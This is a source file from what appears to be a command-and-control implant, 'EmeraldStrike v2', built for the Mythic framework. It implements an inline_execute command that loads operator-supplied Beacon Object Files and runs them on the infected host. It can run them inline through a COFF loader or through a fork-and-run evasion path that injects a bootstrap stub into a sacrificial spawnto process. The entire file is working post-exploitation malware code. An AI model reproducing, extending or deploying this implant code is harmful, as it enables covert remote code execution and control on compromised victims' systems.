// EmeraldStrike v2 — inline_execute command (src/commands/cmd_inline_execute.cc, P3 W-A)
//
// Wire (frozen; translator _CMD_SCHEMAS["inline_execute"], mirrored in
// tests/mock_mythic_server.py MOCK_CMD_SCHEMAS, packed by
// agent_functions/inline_execute.py):
//   fork_and_run_int:int32 -> bof_data:b64 -> bof_args:b64
// The agent parses IN ORDER. The translator decodes the b64 fields, so
// parser_bytes yields the raw COFF object bytes and the raw bof_pack'd
// argument blob (CS big-endian z/Z/i/s/b — the BOF consumes it through
// BeaconData*).
//
// fork_and_run_int selects the mode: 0 runs the COFF on the tasking thread via
// src/bof/coff_loader.cc (output captured in inst->BofOutput, CALLBACK_ERROR
// (0x0d) flags the response as an error); 1 hands the COFF + packed args to
// fork_run_bof() — the BOF bootstrap PIC stub runs inside a sacrificial
// spawnto process and the pipe output is returned.

#include "config.h"
#ifdef INCLUDE_CMD_INLINE_EXECUTE

#include "commands.h"
#include "common.h"
#include "../bof/bof_loader.h"
#include "evasion/fork_and_run.h"

VOID cmd_inline_execute(PINSTANCE inst, PPARSER args, PPACKAGE response) {
    // Wire order is the contract: fork_and_run_int -> bof_data -> bof_args.
    // v1 semantics: the first int is a fork flag selecting between the inline
    // COFF run (tasking thread) and the fork-and-run BOF bootstrap (sacrificial
    // spawnto process via the stamped BOF_BOOTSTRAP PIC stub).
    DWORD fork_flag = parser_int32(args);
    DWORD bof_len = 0;
    BYTE* bof = parser_bytes(args, &bof_len);
    DWORD packed_len = 0;
    BYTE* packed = parser_bytes(args, &packed_len);

    if (!bof || bof_len == 0) {
        package_add_string(inst, response,
            XSTR("Usage: inline_execute -BOF <bof.o> [-Arguments 'args' -ArgumentTypes '<zZisb>']"));
        response->is_error = TRUE;
        return;
    }

    // no args is legal: go(NULL, 0) — BOFs without args parse nothing
    if (!packed) packed_len = 0;

    // ---- Fork-and-run path: BOF bootstrap stub in a sacrificial process ----
    if (fork_flag) {
        DBG(inst, "[ES] cmd_inline_execute [fork-and-run]");
        BYTE* output = NULL;
        DWORD output_len = 0;

        if (!fork_run_bof(inst, bof, bof_len, packed, packed_len,
                          &output, &output_len)) {
            package_add_string(inst, response,
                XSTR("fork-and-run failed (no spawnto configured or BOF stub not built)"));
            response->is_error = TRUE;
            return;
        }

        if (output && output_len > 0) {
            package_add_bytes(inst, response, output, output_len);
            es_free(inst, output);
        } else {
            package_add_string(inst, response, XSTR("(no output)"));
        }
        return;
    }

    // ---- Inline path (original) ----
    bof_capture_reset(inst);

    DWORD rc = bof_execute_coff(inst, bof, bof_len, packed, packed_len, response);
    if (rc == 0) {
        // transfer captured BeaconOutput/BeaconPrintf bytes (multiple
        // outputs concatenate in emission order)
        if (inst->BofOutputLen > 0) {
            package_add_bytes(inst, response,
                              (const BYTE*)inst->BofOutput, inst->BofOutputLen);
        }
        if (bof_capture_had_error()) {
            response->is_error = TRUE;
        }
    }

    // free the capture buffer either way (the response holds a copy)
    bof_capture_reset(inst);
}

#endif // INCLUDE_CMD_INLINE_EXECUTE
